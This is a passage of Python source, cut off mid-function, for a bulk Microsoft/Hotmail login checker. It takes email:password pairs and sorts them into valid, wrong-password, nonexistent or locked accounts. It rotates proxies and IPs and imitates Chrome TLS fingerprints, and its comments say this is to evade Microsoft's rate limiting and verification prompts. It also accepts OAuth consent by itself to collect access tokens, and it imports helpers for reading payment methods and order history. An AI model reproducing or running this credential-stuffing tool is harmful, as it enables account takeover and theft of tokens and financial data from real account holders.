import html
import os
import queue
import random
import re
import threading
import time
import urllib.parse

import requests

try:
    from curl_cffi import requests as _cf_requests
except ImportError:
    _cf_requests = None

from .browser import (
    get_payment_methods,
    is_email_format_valid,
    run_or_stop,
    sleep_seconds,
)
from .config import REDIRECT_URI, SCOPES, TENANT
from .country_resolver import resolve_account_country
from .order_history import get_order_history
from .logs import worker_log
from .storage import append_unique_lines, save_data, sequential_file_access, upsert_token_jsonl
from ..settings_store import SettingsStore
from ..proxy_support import (
    build_requests_proxies,
    build_requests_proxies_with_error,
    configure_requests_session,
    pick_reachable_proxy,
)

LOGIN_SUCCESS = "Success"
LOGIN_WRONG_PASS = "WrongPassword"
LOGIN_NOT_EXIST = "NotExist"
LOGIN_TOO_MANY = "TooManyRequests"
LOGIN_HELP_US = "HelpUs"
LOGIN_ACCOUNT_LOCKED = "AccountLocked"
LOGIN_NOT_ACCESS_TOKEN = "NotAccessToken"
LOGIN_ERROR = "Error"

USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
)
TOKEN_URL = f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/token"

_BROWSER_PROFILES = (
    {
        "impersonate": "chrome131",
        "user_agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
        ),
        "sec_ch_ua": '"Google Chrome";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
        "accept_language": "en-US,en;q=0.9",
    },
    {
        "impersonate": "chrome124",
        "user_agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
        ),
        "sec_ch_ua": '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
        "accept_language": "en-US,en;q=0.9",
    },
    {
        "impersonate": "chrome136",
        "user_agent": (
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
            "(KHTML, like Gecko) Chrome/136.0.0.0 Safari/537.36"
        ),
        "sec_ch_ua": '"Chromium";v="136", "Google Chrome";v="136", "Not.A/Brand";v="99"',
        "accept_language": "en-US,en;q=0.8",
    },
)


def _safe_int(value, default_value: int) -> int:
    try:
        return int(str(value).strip())
    except Exception:
        return int(default_value)


def _load_live_runtime_values(runtime_config):
    try:
        settings = SettingsStore().load()
    except Exception:
        settings = {}

    timeout_seconds = max(
        5,
        _safe_int(settings.get("thread_timeout", runtime_config.timeout_seconds), runtime_config.timeout_seconds),
    )
    rest_seconds = max(
        0,
        _safe_int(settings.get("thread_rest", runtime_config.worker_rest_seconds), runtime_config.worker_rest_seconds),
    )
    use_proxy = bool(settings.get("use_proxy", runtime_config.use_proxy))
    return timeout_seconds, rest_seconds, use_proxy


_WORKER_PROXY_INDEX = random.randint(0, 10000)


def _pick_random_proxy(runtime_config, use_proxy: bool | None = None):
    global _WORKER_PROXY_INDEX
    proxy_enabled = runtime_config.use_proxy if use_proxy is None else bool(use_proxy)
    if not proxy_enabled:
        return None
    if not runtime_config.proxy_file or not os.path.exists(runtime_config.proxy_file):
        return None
    try:
        from vpn_proxy_client import probe_proxy_alive
    except ImportError:
        probe_proxy_alive = None
    try:
        with open(runtime_config.proxy_file, "r", encoding="utf-8") as f:
            proxies = [line.strip() for line in f if line.strip()]
        if not proxies:
            return None
        total = len(proxies)
        for _ in range(total):
            _WORKER_PROXY_INDEX += 1
            cand = proxies[_WORKER_PROXY_INDEX % total]
            if probe_proxy_alive is None or probe_proxy_alive(cand, timeout=4.5):
                return cand
        return None
    except Exception:
        return None


def _load_runtime_proxies(runtime_config) -> list[str]:
    if not runtime_config.proxy_file or not os.path.exists(runtime_config.proxy_file):
        return []
    with open(runtime_config.proxy_file, "r", encoding="utf-8") as f:
        return [line.strip() for line in f if line.strip()]


def _build_login_proxy_attempts(
    runtime_config,
    *,
    use_proxy: bool,
    preferred_proxy: str | None = None,
    max_attempts: int | None = None,
) -> list[str | None]:
    if not use_proxy:
        return [None]

    proxies = _load_runtime_proxies(runtime_config)
    if not proxies:
        return [None]

    attempts: list[str | None] = []
    seen: set[str] = set()

    def _push(proxy: str | None):
        text = str(proxy or "").strip()
        if not text or text in seen:
            return
        seen.add(text)
        attempts.append(text)

    _push(preferred_proxy)
    candidates = [proxy for proxy in proxies if proxy not in seen]
    limit = None if max_attempts is None else max(1, int(max_attempts))
    while candidates and (limit is None or len(attempts) < limit):
        proxy = pick_reachable_proxy(
            candidates,
            proxy_file=runtime_config.proxy_file,
            probe_timeout_seconds=0.35,
        )
        if not proxy:
            break
        _push(proxy)
        candidates = [item for item in candidates if item != proxy]

    return attempts or [None]


def _format_output_entry(account: str, status: str, message: str) -> str:
    return f"{str(account or '').strip()} | STATUS: {str(status or '').strip()} | MESSAGE: {str(message or '').strip()}"


def _remove_account_from_source(accounts_file: str, account_line: str, file_lock, log_queue, worker_id: int):
    try:
        if not accounts_file or not os.path.exists(accounts_file):
            return False
        target = str(account_line or "").strip()
        with sequential_file_access(
            file_lock,
            log_queue=log_queue,
            owner=f"remove_account:{os.path.basename(str(accounts_file or 'accounts.txt'))}",
        ):
            with open(accounts_file, "r", encoding="utf-8") as f:
                raw_lines = [ln.rstrip("\n") for ln in f]
            new_lines = [ln for ln in raw_lines if ln.strip() and ln.strip() != target]
            if len(new_lines) == len([ln for ln in raw_lines if ln.strip()]):
                return False
            with open(accounts_file, "w", encoding="utf-8") as f:
                for ln in new_lines:
                    f.write(ln + "\n")
                f.flush()
                try:
                    os.fsync(f.fileno())
                except Exception:
                    pass
        return True
    except Exception as exc:
        worker_log(log_queue, worker_id, f"Remove account failed: {exc}", level="WARN")
        return False


def _pick_browser_profile() -> dict[str, str]:
    return random.choice(_BROWSER_PROFILES)


def _create_ms_headers(
    extra: dict | None = None,
    *,
    profile: dict[str, str] | None = None,
    mode: str = "nav",
    referer: str | None = None,
    origin: str | None = None,
) -> dict[str, str]:
    prof = profile or _BROWSER_PROFILES[0]
    if mode == "token":
        headers = {
            "accept": "application/json, text/plain, */*",
            "accept-language": prof["accept_language"],
            "content-type": "application/x-www-form-urlencoded",
            "user-agent": prof["user_agent"],
        }
    elif mode == "form":
        headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "accept-language": prof["accept_language"],
            "cache-control": "max-age=0",
            "content-type": "application/x-www-form-urlencoded",
            "sec-ch-ua": prof["sec_ch_ua"],
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "same-origin",
            "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
            "user-agent": prof["user_agent"],
        }
        if origin:
            headers["origin"] = origin
        if referer:
            headers["referer"] = referer
    else:
        headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
            "accept-language": prof["accept_language"],
            "sec-ch-ua": prof["sec_ch_ua"],
            "sec-ch-ua-mobile": "?0",
            "sec-ch-ua-platform": '"Windows"',
            "sec-fetch-dest": "document",
            "sec-fetch-mode": "navigate",
            "sec-fetch-site": "same-origin" if referer else "none",
            "sec-fetch-user": "?1",
            "upgrade-insecure-requests": "1",
            "user-agent": prof["user_agent"],
        }
        if referer:
            headers["referer"] = referer
    if extra:
        headers.update(extra)
    return headers


def _create_login_session(proxy_config: dict[str, str] | None, profile: dict[str, str]):
    """Tao session TLS giong trinh duyet Chrome (curl_cffi) de giam bi Microsoft chan 429/TooManyRequests."""
    session = None
    if _cf_requests is not None:
        for imp in (profile.get("impersonate", "chrome"), "chrome"):
            try:
                session = _cf_requests.Session(impersonate=imp)
                session.trust_env = False
                break
            except Exception:
                session = None
    if session is None:
        session = requests.Session()
        configure_requests_session(session)
    if proxy_config:
        session.proxies.update(proxy_config)
    session._hotmail_ua = profile["user_agent"]
    return session


def _build_requests_proxy(proxy: str | None) -> tuple[dict[str, str] | None, str | None]:
    return build_requests_proxies_with_error(proxy)


def _trim_for_error(value: str, limit: int = 240) -> str:
    normalized = re.sub(r"\s+", " ", str(value or "")).strip()
    return normalized if len(normalized) <= limit else normalized[:limit]


def _is_retryable_network_error(message: str | None) -> bool:
    lower_text = str(message or "").strip().lower()
    if not lower_text:
        return False
    tokens = (
        "proxyerror",
        "connecttimeout",
        "read timed out",
        "timed out",
        "connection aborted",
        "connectionreseterror",
        "remote end closed connection without response",
        "remotedisconnected",
        "badstatusline",
        "temporarily unavailable",
        "max retries exceeded",
        "certificate verify failed",
        "self-signed certificate",
        "sslcertverificationerror",
        "sslerror",
        "failed to perform",
        "curl: (7)",
        "curl: (28)",
        "curl: (35)",
        "curl: (52)",
        "curl: (55)",
        "curl: (56)",
        "curl: (97)",
        "proxy connect aborted",
        "empty reply from server",
        "recv failure",
    )
    return any(token in lower_text for token in tokens)


def _compute_proxy_attempt_timeout(timeout: int, proxy_enabled: bool, attempt_count: int) -> int:
    base_timeout = max(5, int(timeout))
    if not proxy_enabled:
        return base_timeout
    if attempt_count <= 1:
        return base_timeout
    return max(8, min(base_timeout, 15))


_SHARED_PROXY_CLIENT = None
_SHARED_PROXY_CLIENT_SIG = None
_SHARED_PROXY_LOCK = threading.Lock()


def _get_shared_proxy_client():
    global _SHARED_PROXY_CLIENT, _SHARED_PROXY_CLIENT_SIG
    worker_check_root = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
    data_dir = os.path.join(worker_check_root, "data")
    config_dir = os.path.join(worker_check_root, "config")
    try:
        from vpn_proxy_client import DockerProxyClient, load_proxy_servers_from_disk
    except ImportError:
        return None
    urls = load_proxy_servers_from_disk(data_dir=data_dir, config_dir=config_dir)
    if not urls:
        return None
    sig = (tuple(urls),)
    wid_file = os.path.join(data_dir, "worker_id.txt")
    wid = ""
    if os.path.exists(wid_file):
        try:
            with open(wid_file, "r", encoding="utf-8") as f:
                wid = f.read().strip()
        except Exception:
            pass
    if not wid:
        wid = os.environ.get("RENDER_EXTERNAL_URL", "").strip() or os.environ.get("RENDER_SERVICE_NAME", "").strip() or "worker_check"
    with _SHARED_PROXY_LOCK:
        if _SHARED_PROXY_CLIENT is None or _SHARED_PROXY_CLIENT_SIG != (sig, wid):
            _SHARED_PROXY_CLIENT = DockerProxyClient(urls, worker_id=wid)
            _SHARED_PROXY_CLIENT_SIG = (sig, wid)
        return _SHARED_PROXY_CLIENT


def _mask_proxy_for_log(proxy_url: str | None) -> str:
    text = str(proxy_url or "").strip()
    if "@" in text:
        scheme_part = text.split("://", 1)[0] + "://" if "://" in text else ""
        return scheme_part + text.rsplit("@", 1)[-1]
    return text


def _rotate_local_proxy_ip(proxy_url: str | None) -> None:
    """Yeu cau cong proxy local (neu dung) doi sang IP US khac ngay lap tuc."""
    text = str(proxy_url or "").strip()
    if not text:
        return
    try:
        parsed = urllib.parse.urlparse(text if "://" in text else f"http://{text}")
        if parsed.hostname in ("127.0.0.1", "localhost") and parsed.port:
            requests.post(
                f"http://{parsed.hostname}:{parsed.port}/__rotate_ip",
                timeout=4.0,
                proxies={"http": None, "https": None},
            )
    except Exception:
        pass


def _rotate_login_proxy(
    proxy_client,
    lease_holder: list | None,
    base_attempts: list[str | None],
    idx: int,
    total_attempts: int,
    current_proxy: str | None,
) -> bool:
    """Tra proxy cu kem rotate=True va cap slot/IP moi cho lan thu ke tiep."""
    if proxy_client is not None and lease_holder is not None:
        proxy_client.release_direct_lease(lease_holder[0], rotate=True)
        new_lease = proxy_client.lease_direct_proxy()
        if new_lease is None:
            time.sleep(0.8)
            new_lease = proxy_client.lease_direct_proxy()
        lease_holder[0] = new_lease
        if new_lease and new_lease.get("proxy_url"):
            base_attempts[idx % total_attempts] = new_lease["proxy_url"]
            return True
        return False

    if total_attempts > 1:
        next_proxy = base_attempts[(idx + 1) % total_attempts]
        _rotate_local_proxy_ip(next_proxy)
    else:
        _rotate_local_proxy_ip(current_proxy)
    return True


def _too_many_retry_limit(message: str | None) -> int:
    lower = str(message or "").lower()
    if "too many incorrect" in lower or "bad user credential" in lower:
        return 1
    return 3


def authenticate_with_retry(
    email: str,
    password: str,
    runtime_config,
    timeout: int,
    *,
    use_proxy: bool | None = None,
    preferred_proxy: str | None = None,
    max_attempts: int | None = None,
    proxy_client=None,
    lease_holder: list | None = None,
):
    proxy_enabled = runtime_config.use_proxy if use_proxy is None else bool(use_proxy)
    attempts = [preferred_proxy] if (proxy_client is not None and preferred_proxy) else _build_login_proxy_attempts(
        runtime_config,
        use_proxy=proxy_enabled,
        preferred_proxy=preferred_proxy,
        max_attempts=max_attempts,
    )
    final_session = None
    last_status = LOGIN_ERROR
    last_message = "Login failed"
    last_tokens = None
    last_proxy = None

    non_retry_statuses = {
        LOGIN_SUCCESS,
        LOGIN_WRONG_PASS,
        LOGIN_NOT_EXIST,
        LOGIN_ACCOUNT_LOCKED,
        LOGIN_NOT_ACCESS_TOKEN,
    }

    base_attempts = attempts or [None]
    total_attempts = len(base_attempts)
    max_help_us_retries = 3
    help_us_retries = 0
    too_many_retries = 0
    max_network_retries = max(total_attempts, 4)
    network_retries = 0
    idx = 0

    while True:
        proxy = base_attempts[idx] if idx < total_attempts else base_attempts[idx % total_attempts]
        proxy_config, proxy_error = _build_requests_proxy(proxy)
        if proxy_error:
            last_status = LOGIN_ERROR
            last_message = proxy_error
            last_tokens = None
            last_proxy = proxy
            if proxy_enabled and proxy is not None and (idx + 1) < total_attempts:
                idx += 1
                continue
            break

        profile = _pick_browser_profile()
        session = _create_login_session(proxy_config, profile)
        attempt_timeout = _compute_proxy_attempt_timeout(timeout, proxy_enabled, total_attempts)

        try:
            status, message, tokens = request_login_and_token(
                session,
                email,
                password,
                runtime_config,
                attempt_timeout,
                profile=profile,
            )
        except Exception as exc:
            status, message, tokens = LOGIN_ERROR, str(exc), None

        last_status = status or LOGIN_ERROR
        last_message = message or "Login failed"
        last_tokens = tokens
        last_proxy = proxy

        if status == LOGIN_SUCCESS and tokens:
            final_session = session
            break

        try:
            session.close()
        except Exception:
            pass

        # Neu bi HelpUs va dang bat proxy -> doi IP moi va thu lai toi da 3 lan
        if status == LOGIN_HELP_US and proxy_enabled and help_us_retries < max_help_us_retries:
            help_us_retries += 1
            if not _rotate_login_proxy(proxy_client, lease_holder, base_attempts, idx, total_attempts, proxy):
                break
            idx += 1
            continue

        # Neu bi TooManyRequests va dang bat proxy -> doi IP moi + nghi nhip ngan tranh rate-limit roi thu lai
        if status == LOGIN_TOO_MANY and proxy_enabled and too_many_retries < _too_many_retry_limit(last_message):
            too_many_retries += 1
            if not _rotate_login_proxy(proxy_client, lease_holder, base_attempts, idx, total_attempts, proxy):
                break
            time.sleep(random.uniform(0.9, 1.8))
            idx += 1
            continue

        should_retry = (
            proxy_enabled
            and status not in non_retry_statuses
            and status not in (LOGIN_HELP_US, LOGIN_TOO_MANY)
            and _is_retryable_network_error(message)
            and network_retries < max_network_retries
        )
        if not should_retry:
            break
        network_retries += 1
        if not _rotate_login_proxy(proxy_client, lease_holder, base_attempts, idx, total_attempts, proxy):
            break
        time.sleep(0.5)
        idx += 1

    return final_session, last_status, last_message, last_tokens, last_proxy


def _normalize_scope(scope: str) -> str:
    return " ".join(str(scope or "").split())


def _has_required_scopes(returned_scope: str, requested_scope: str) -> bool:
    returned = {part.lower() for part in str(returned_scope or "").split()}
    required = {
        part.lower()
        for part in str(requested_scope or "").split()
        if part.lower() != "offline_access"
    }
    return required.issubset(returned)


def _contains_any(lower_text: str, *tokens: str) -> bool:
    return any(token in lower_text for token in tokens)


def format_login_status_message(status: str | None, message: str | None, *, localized: bool = False) -> str:
    raw_message = _trim_for_error(message or "")
    lower = raw_message.lower()

    if status == LOGIN_NOT_EXIST:
        return "Email khong ton tai" if localized else (raw_message or "Microsoft account does not exist.")
    if status == LOGIN_WRONG_PASS:
        return "Sai mat khau" if localized else (raw_message or "Wrong password.")
    if status == LOGIN_HELP_US:
        return "Yeu cau xac minh them" if localized else (raw_message or "Additional verification required.")
    if status == LOGIN_ACCOUNT_LOCKED:
        return "Tai khoan da khoa" if localized else (raw_message or "Account locked.")
    if status == LOGIN_NOT_ACCESS_TOKEN:
        if localized:
            detail = raw_message or "Khong lay duoc token"
            return f"Khong lay duoc token: {detail}" if raw_message else detail
        return raw_message or "Authorization code/token was not returned."
    if status == LOGIN_TOO_MANY:
        if localized:
            if "temporarily unavailable" in lower:
                return "Microsoft tam thoi khong cho dang nhap, thu lai sau"
            if "retry later" in lower:
                return "Dang nhap qua nhieu lan, hay thu lai sau"
            if "incorrect account or password" in lower or "incorrect" in lower:
                return "Nhap sai tai khoan hoac mat khau qua nhieu lan"
            if "too many sign-in attempts" in lower or "tried to sign in too many times" in lower:
                return "Tai khoan bi gioi han dang nhap do thu qua nhieu lan"
            return raw_message or "Bi gioi han dang nhap"

        return raw_message or "Too many sign-in attempts."

    return raw_message


def _try_extract_ppft(html_text: str) -> str | None:
    patterns = (
        r"""<input[^>]*name=["']PPFT["'][^>]*value=["'](?P<v>[^"']*)["']""",
        r"""name=["']PPFT["'][^>]*value=["'](?P<v>[^"']*)["']""",
        r"""value=["'](?P<v>[^"']*)["'][^<]{0,400}?name=["']PPFT["']""",
        r"""<input type=\\"hidden\\" name=\\"PPFT\\"[^>]*value=\\"(?P<v>.*?)\\""",
    )
    for pattern in patterns:
        match = re.search(pattern, html_text or "", re.IGNORECASE | re.DOTALL)
        if match:
            value = match.group("v")
            if value:
                return value
    return None


def _try_extract_authorization_code(redirect_url: str) -> str | None:
    parsed = urllib.parse.urlparse(str(redirect_url or ""))
    for raw in (parsed.query, parsed.fragment):
        if not raw:
            continue
        values = urllib.parse.parse_qs(raw, keep_blank_values=True)
        code = values.get("code", [None])[0]
        if code:
            return code
    return None


def _extract_hidden_fields(resp_text: str) -> dict[str, str]:
    fields: dict[str, str] = {}
    for match in re.finditer(r"<input[^>]*type=[\"']hidden[\"'][^>]*>", resp_text or "", re.IGNORECASE):
        tag = match.group(0)
        name_match = re.search(r'name=[\"\']([^\"\']+)[\"\']', tag, re.IGNORECASE)
        if not name_match:
            continue
        value_match = re.search(r'value=[\"\']([^\"\']*)[\"\']', tag, re.IGNORECASE)
        fields[name_match.group(1)] = html.unescape(value_match.group(1) if value_match else "")
    return fields


def _try_extract_form_action(resp_text: str, *preferred_form_ids: str) -> str | None:
    text = resp_text or ""
    for form_id in preferred_form_ids:
        if not form_id:
            continue
        match = re.search(
            rf"<form[^>]*\bid=[\"']{re.escape(form_id)}[\"'][^>]*\baction=[\"'](?P<action>[^\"']*)[\"']",
            text,
            re.IGNORECASE | re.DOTALL,
        )
        if match:
            action = html.unescape(match.group("action") or "").strip()
            return action or None

    match = re.search(
        r"<form[^>]*\baction=[\"'](?P<action>[^\"']*)[\"']",
        text,
        re.IGNORECASE | re.DOTALL,
    )
    if match:
        action = html.unescape(match.group("action") or "").strip()
        return action or None
    return None


def _looks_like_kmsi_page(resp_text: str) -> bool:
    lower = html.unescape(resp_text or "").lower()
    if "<form" not in lower:
        return False
    return _contains_any(
        lower,
        "kmsi",
        "keep me signed in",
        "stay signed in",
        "stay signed",
    )


def _unescape_js_text(raw: str) -> str:
    text = html.unescape(raw or "")
    return (
        text.replace("\\'", "'")
        .replace('\\"', '"')
        .replace("\\u0027", "'")
        .replace("\\u0022", '"')
        .replace("\\/", "/")
    )


def _extract_server_err_text(response_text: str) -> str:
    text = response_text or ""
    m = re.search(r'sErrTxt["\']?\s*:\s*"((?:\\.|[^"\\])*)"', text, re.IGNORECASE)
    if m:
        return _unescape_js_text(m.group(1)).strip()
    m = re.search(r"sErrTxt['\"]?\s*:\s*'((?:\\.|[^'\\])*)'", text, re.IGNORECASE)
    if m:
        return _unescape_js_text(m.group(1)).strip()
    return ""


def _extract_meta_or_js_redirect(response_text: str, base_url: str) -> str | None:
    text = response_text or ""
    meta = re.search(
        r'<meta[^>]+http-equiv=["\']refresh["\'][^>]+content=["\'][^"\']*url=([^"\';\s>]+)',
        text,
        re.IGNORECASE,
    )
    if meta:
        return urllib.parse.urljoin(base_url, html.unescape(meta.group(1).strip()))
    js_loc = re.search(
        r'(?:window\.)?location(?:\.href)?\s*(?:=|\.replace\()\s*["\'](https?://[^"\']+)["\']',
        text,
        re.IGNORECASE,
    )
    if js_loc:
        return _unescape_js_text(js_loc.group(1).strip())
    return None


def _categorize_login_response(response_text: str) -> tuple[str | None, str]:
    text = _unescape_js_text(response_text)
    lower = text.lower()

    if _contains_any(
        lower,
        "temporarily unavailable",
        "service is unavailable",
        "service unavailable",
        "server is busy",
        "we can't sign you in right now",
        "can't sign you in right now",
    ):
        return LOGIN_TOO_MANY, "Microsoft sign-in is temporarily unavailable. Retry later."
    if _contains_any(
        lower,
        "too many times with an incorrect account or password",
        "too many incorrect",
        "too many incorrect attempts",
        "too many signin attempts",
        "bad user credential or too many signin attempts",
    ):
        return LOGIN_TOO_MANY, "Too many incorrect account/password attempts."
    if _contains_any(
        lower,
        "you've tried to sign in too many times",
        "tried to sign in too many times",
        "too many sign-in attempts",
        "too many requests",
        "trop de fois",
        "muitas vezes",
        "demasiadas veces",
        "zu oft",
        "retry later",
    ):
        return LOGIN_TOO_MANY, "Too many sign-in attempts. Retry later."
    if _contains_any(
        lower,
        "that microsoft account doesn't exist",
        "we couldn't find an account with that username",
        "account doesn't exist",
        "enter a different account",
        "compte microsoft n'existe pas",
        "essa conta da microsoft não existe",
        "esa cuenta de microsoft no existe",
    ):
        return LOGIN_NOT_EXIST, "Microsoft account does not exist."
    if _contains_any(
        lower,
        "your account or password is incorrect",
        "password is incorrect",
        "incorrect password",
        "wrong password",
        "invalid credentials",
        "mot de passe est incorrect",
        "senha está incorreta",
        "contraseña es incorrecta",
        "kennwort ist falsch",
    ):
        return LOGIN_WRONG_PASS, "Wrong password."
    if _contains_any(
        lower,
        "help us protect your account",
        "verify your identity",
        "approve sign in request",
        "additional verification",
        "two-step verification",
        "authenticator",
        "recover your account",
        "https://account.live.com/recover",
        "https://account.live.com/ar/cancel",
    ):
        return LOGIN_HELP_US, "Additional verification required."
    if _contains_any(
        lower,
        "account has been locked",
        "your account is locked",
        "temporarily suspended",
        "https://account.live.com/abuse",
    ):
        return LOGIN_ACCOUNT_LOCKED, "Account locked."
    return None, ""


def _resolve_followup_result(
    session,
    value: str | None,
    timeout: int,
    profile: dict[str, str] | None = None,
) -> tuple[str | None, str | None]:
    current = str(value or "").strip()
    if not current:
        return None, None
    if not current.startswith("http"):
        return current, None

    for _ in range(6):
        code = _try_extract_authorization_code(current)
        if code:
            return current, current
        response = session.get(
            current,
            headers=_create_ms_headers(profile=profile, mode="nav", referer=current),
            timeout=timeout,
            allow_redirects=False,
        )
        location = response.headers.get("Location")
        if location:
            current = urllib.parse.urljoin(current, location)
            continue
        return response.text, current
    return current, current


def _submit_hidden_form(
    session,
    post_url: str,
    resp_text: str,
    timeout: int,
    profile: dict[str, str] | None = None,
) -> str | None:
    fields = _extract_hidden_fields(resp_text)
    if not fields:
        return None
    parsed = urllib.parse.urlparse(post_url)
    origin = f"{parsed.scheme}://{parsed.netloc}" if parsed.scheme and parsed.netloc else None
    response = session.post(
        post_url,
        data=fields,
        headers=_create_ms_headers(profile=profile, mode="form", origin=origin, referer=post_url),
        timeout=timeout,
        allow_redirects=False,
    )
    location = response.headers.get("Location")
    if location:
        return urllib.parse.urljoin(post_url, location)
    return response.text


def _handle_kmsi_page(
    session,
    page_url: str,
    resp_text: str,
    timeout: int,
    profile: dict[str, str] | None = None,
) -> str | None:
    form_data = _extract_hidden_fields(resp_text)
    if not form_data:
        return None

    action = _try_extract_form_action(resp_text, "kmsiForm", "fmHF") or str(page_url or "").strip()
    if not action:
        return None
    if not action.startswith("http"):
        action = urllib.parse.urljoin(page_url, action)

    form_data["ucaction"] = "No"
    parsed = urllib.parse.urlparse(action)
    origin = f"{parsed.scheme}://{parsed.netloc}" if parsed.scheme and parsed.netloc else None
    headers = _create_ms_headers(profile=profile, mode="form", origin=origin, referer=page_url)
    kmsi_resp = session.post(action, data=form_data, headers=headers, timeout=timeout, allow_redirects=False)
    location = kmsi_resp.headers.get("Location")
    if location:
        return urllib.parse.urljoin(action, location)
    return kmsi_resp.text


def _handle_consent_page(
    session,
    post_url: str,
    resp_text: str,
    timeout: int,
    profile: dict[str, str] | None = None,
) -> str | None:
    form_data = _extract_hidden_fields(resp_text)
    if not form_data:
        return None
    parsed = urllib.parse.urlparse(post_url)
    origin = f"{parsed.scheme}://{parsed.netloc}" if parsed.scheme and parsed.netloc else None
    headers = _create_ms_headers(profile=profile, mode="form", origin=origin, referer=post_url)
    session.post(post_url, data=form_data, headers=headers, timeout=timeout, allow_redirects=False)
    form_data["ucaction"] = "Yes"
    consent_resp = session.post(post_url, data=form_data, headers=headers, timeout=timeout, allow_redirects=False)
    location = consent_resp.headers.get("Location")
    if location:
        return urllib.parse.urljoin(post_url, location)
    return consent_resp.text


def request_login_and_token(
    session,
    email: str,
    password: str,
    runtime_config,
    timeout: int,
    profile: dict[str, str] | None = None,
) -> tuple[str, str, dict | None]:
    prof = profile or _BROWSER_PROFILES[0]
    requested_scope = " ".join(SCOPES)
    auth_url = (
        f"https://login.microsoftonline.com/{TENANT}/oauth2/v2.0/authorize?"
        + urllib.parse.urlencode(
            {
                "client_id": runtime_config.client_id,
                "response_type": "code",
                "redirect_uri": REDIRECT_URI,
                "scope": requested_scope,
                "login_hint": email,
                "mkt": "en-US",
                "ui_locales": "en-US",
            }
        )
    )
    token_headers = _create_ms_headers(profile=prof, mode="token")

    try:
        response = session.get(
            auth_url,
            headers=_create_ms_headers(profile=prof, mode="nav"),
            timeout=timeout,
            allow_redirects=True,
        )
        if response.status_code == 429:
            return LOGIN_TOO_MANY, "Too many sign-in attempts. Retry later.", None
        body = response.text

        match = re.search(r'https://login\.live\.com/ppsecure/post\.srf\?([^"\'\s<>]+)', body, re.IGNORECASE | re.DOTALL)
        if not match:
            match = re.search(r'(https://login\.live\.com/ppsecure/post\.srf\?[^"\'\s<>]+)', body, re.IGNORECASE | re.DOTALL)
        if not match:
            status, message = _categorize_login_response(body)
            if status:
                return status, message, None
            return LOGIN_ERROR, "Login page did not expose post.srf action.", None

        post_url = match.group(1) if match.group(1).startswith("http") else f"https://login.live.com/ppsecure/post.srf?{match.group(1)}"
        ppft = _try_extract_ppft(body)
        if not ppft:
            return LOGIN_ERROR, "Login page did not expose PPFT.", None

        login_data = {
            "ps": "2",
            "PPFT": ppft,
            "PPSX": "Passp",
            "NewUser": "1",
            "login": email,
            "loginfmt": email,
            "passwd": password,
            "type": "11",
            "LoginOptions": "1",
            "i13": "1",
            "CookieDisclosure": "0",
            "IsFidoSupported": "1",
        }
        post_headers = _create_ms_headers(
            profile=prof,
            mode="form",
            origin="https://login.live.com",
            referer=str(getattr(response, "url", "") or post_url),
        )
        login_resp = session.post(post_url, data=login_data, headers=post_headers, timeout=timeout, allow_redirects=False)
        redirect_or_body = login_resp.headers.get("Location") or login_resp.text

        if not login_resp.headers.get("Location"):
            if login_resp.status_code == 429:
                return LOGIN_TOO_MANY, "Too many sign-in attempts. Retry later.", None
            if login_resp.status_code >= 500:
                return LOGIN_ERROR, f"Microsoft sign-in temporarily unavailable (HTTP {login_resp.status_code}).", None

            status, message = _categorize_login_response(login_resp.text)
            if status:
                return status, message, None

            followup_url = _try_extract_form_action(login_resp.text, "fmHF")
            if followup_url:
                if not followup_url.startswith("http"):
                    followup_url = urllib.parse.urljoin("https://login.live.com/", followup_url.lstrip("/"))

                lower_url = followup_url.lower()
                if "update?mkt=" in lower_url or "consent" in lower_url:
                    redirect_or_body = _handle_consent_page(session, followup_url, login_resp.text, timeout, prof)
                elif "kmsi" in lower_url:
                    redirect_or_body = _handle_kmsi_page(session, followup_url, login_resp.text, timeout, prof)
                elif "confirm?mkt=" in lower_url or "add?mkt=" in lower_url:
                    return LOGIN_HELP_US, "Additional verification required.", None
                else:
                    redirect_or_body = _submit_hidden_form(session, followup_url, login_resp.text, timeout, prof)
            else:
                meta_or_js = _extract_meta_or_js_redirect(login_resp.text, post_url)
                if meta_or_js:
                    redirect_or_body = meta_or_js
                else:
                    err_txt = _extract_server_err_text(login_resp.text)
                    if err_txt:
                        status, message = _categorize_login_response(err_txt)
                        if status:
                            return status, message, None
                        return LOGIN_ERROR, f"Microsoft login error: {_trim_for_error(err_txt)}", None
                    snippet = _trim_for_error(re.sub(r"<[^>]+>", " ", login_resp.text or ""))
                    if login_resp.status_code == 400 and snippet:
                        return LOGIN_TOO_MANY, snippet, None
                    return LOGIN_ERROR, f"Unexpected post-login response (HTTP {login_resp.status_code}).", None

        redirect_or_body, followup_url = _resolve_followup_result(session, redirect_or_body, timeout, prof)
        code = _try_extract_authorization_code(str(redirect_or_body or ""))

        if not code and redirect_or_body and not str(redirect_or_body).strip().startswith("http") and _looks_like_kmsi_page(str(redirect_or_body)):
            kmsi_next = _handle_kmsi_page(session, followup_url or post_url, str(redirect_or_body), timeout, prof)
            if kmsi_next:
                redirect_or_body, _ = _resolve_followup_result(session, kmsi_next, timeout, prof)
                code = _try_extract_authorization_code(str(redirect_or_body or ""))

        if not code:
            status, message = _categorize_login_response(str(redirect_or_body or ""))
            if status:
                return status, message, None
            return LOGIN_NOT_ACCESS_TOKEN, "Authorization code was not returned after login.", None

        token_resp = session.post(
            TOKEN_URL,
            data={
                "client_id": runtime_config.client_id,
                "grant_type": "authorization_code",
                "code": code,
                "redirect_uri": REDIRECT_URI,
